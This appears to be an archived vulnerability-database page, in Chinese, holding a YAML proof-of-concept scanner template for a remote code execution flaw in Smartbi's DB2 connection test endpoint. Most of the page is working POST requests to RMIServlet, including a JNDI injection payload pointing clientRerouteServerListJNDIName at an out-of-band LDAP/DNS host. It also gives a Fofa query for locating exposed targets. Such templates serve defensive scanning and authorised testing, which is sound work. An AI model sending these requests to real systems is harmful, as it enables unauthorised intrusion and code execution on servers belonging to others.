---
title: 'smartbi-db2-biconfigservice-rce-temp: Smartbi DB2 RCE'
cve: ''
severity: 高危
type: ''
vendor: smartbi
product: Smartbi DB2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-db2-biconfigservice-rce-temp.yaml
biupoc_url: https://poc.biu.life/ti/UI8QlxeTmBN_DKaMmyuoz6ZZUB5Yb3t2sel_9JUrDbcj5HmIk50YMNq2YMz4zvZyOnchQy2snE8hRjsk3xDKqXmEPBBPnvs
references:
- https://www.ch35tnut.com/zh-cn/vulnerability/smartbi-rce/
- https://idocdown.com/app/articles/blogs/detail/17330
- https://mrxn.net/jswz/smartbi-authcation-bypass-rce.html
- https://dev.to/sharon_42e16b8da44dabde6d/smartbi-rce-vulnerability-patch-now-before-attackers-do-10bk
- https://cn-sec.com/archives/2222224.html
- https://dev.to/sharon_42e16b8da44dabde6d/smartbi-rce-vulnerability-patch-fast-before-hackers-do-oj5
---

# smartbi-db2-biconfigservice-rce-temp: Smartbi DB2 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UI8QlxeTmBN_DKaMmyuoz6ZZUB5Yb3t2sel_9JUrDbcj5HmIk50YMNq2YMz4zvZyOnchQy2snE8hRjsk3xDKqXmEPBBPnvs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Smartbi DB2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="SMARTBI"

## PoC

```yaml
id: smartbi-db2-biconfigservice-rce-temp

info:
  name: Smartbi DB2 RCE
  author: xpoc
  severity: critical
  verified: true
  description: |
    Fofa: app="SMARTBI"
  solutions: smartbi 小于v10.5.8(20221125)版本（之前版本打patch.2022-11-22补丁也不行）存在db2命令执行漏洞
  reference:
    - https://www.smartbi.com.cn/patchinfo
  tags: smartbi,rce
  created: 2023/06/22

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r1:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet
      body: className=BIConfigService&methodName=testConnection&params=["DB2_V9","","localhost:6688",":clientRerouteServerListJNDIName=","admin","",{"dameng6":false,"secret-key":null,"secret-key-encrypt-type":"0","token-timeout":"60","require-password":"false"}]
    expression: response.status == 200 && response.body.ibcontains(bytes("stackTrace")) && !response.body.ibcontains(bytes("CLIENT_USER_NOT_LOGIN")) && !response.body.ibcontains(bytes("会存在RCE的安全漏洞"))
  r2:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet
      body: className=BIConfigService&methodName=testConnection&params=["DB2_V9","","localhost:6688","BLUDB:clientRerouteServerListJNDIName=ldap://{{oobDNS}}","admin","",{"dameng6":false,"secret-key":null,"secret-key-encrypt-type":"0","token-timeout":"60","require-password":"false"}]
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
  r3:
    request:
      method: POST
      path: /vision/RMIServlet
      body: className=BIConfigService&methodName=testConnection&params=["DB2_V9","","localhost:6688",":clientRerouteServerListJNDIName=","admin","",{"dameng6":false,"secret-key":null,"secret-key-encrypt-type":"0","token-timeout":"60","require-password":"false"}]
    expression: response.status == 200 && response.body.ibcontains(bytes("stackTrace")) && !response.body.ibcontains(bytes("CLIENT_USER_NOT_LOGIN")) && !response.body.ibcontains(bytes("会存在RCE的安全漏洞"))
  r4:
    request:
      method: POST
      path: /vision/RMIServlet
      body: className=BIConfigService&methodName=testConnection&params=["DB2_V9","","localhost:6688","BLUDB:clientRerouteServerListJNDIName=ldap://{{oobDNS}}","admin","",{"dameng6":false,"secret-key":null,"secret-key-encrypt-type":"0","token-timeout":"60","require-password":"false"}]
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: (r1() && r2()) || (r3() && r4())
```

独立文件：[`pocs/2025/2025_smartbi-db2-biconfigservice-rce-temp-smartbi-db2-rce.yaml`](../../pocs/2025/2025_smartbi-db2-biconfigservice-rce-temp-smartbi-db2-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-db2-biconfigservice-rce-temp.yaml
- https://www.ch35tnut.com/zh-cn/vulnerability/smartbi-rce/
- https://idocdown.com/app/articles/blogs/detail/17330
- https://mrxn.net/jswz/smartbi-authcation-bypass-rce.html
- https://dev.to/sharon_42e16b8da44dabde6d/smartbi-rce-vulnerability-patch-now-before-attackers-do-10bk
- https://cn-sec.com/archives/2222224.html
- https://dev.to/sharon_42e16b8da44dabde6d/smartbi-rce-vulnerability-patch-fast-before-hackers-do-oj5
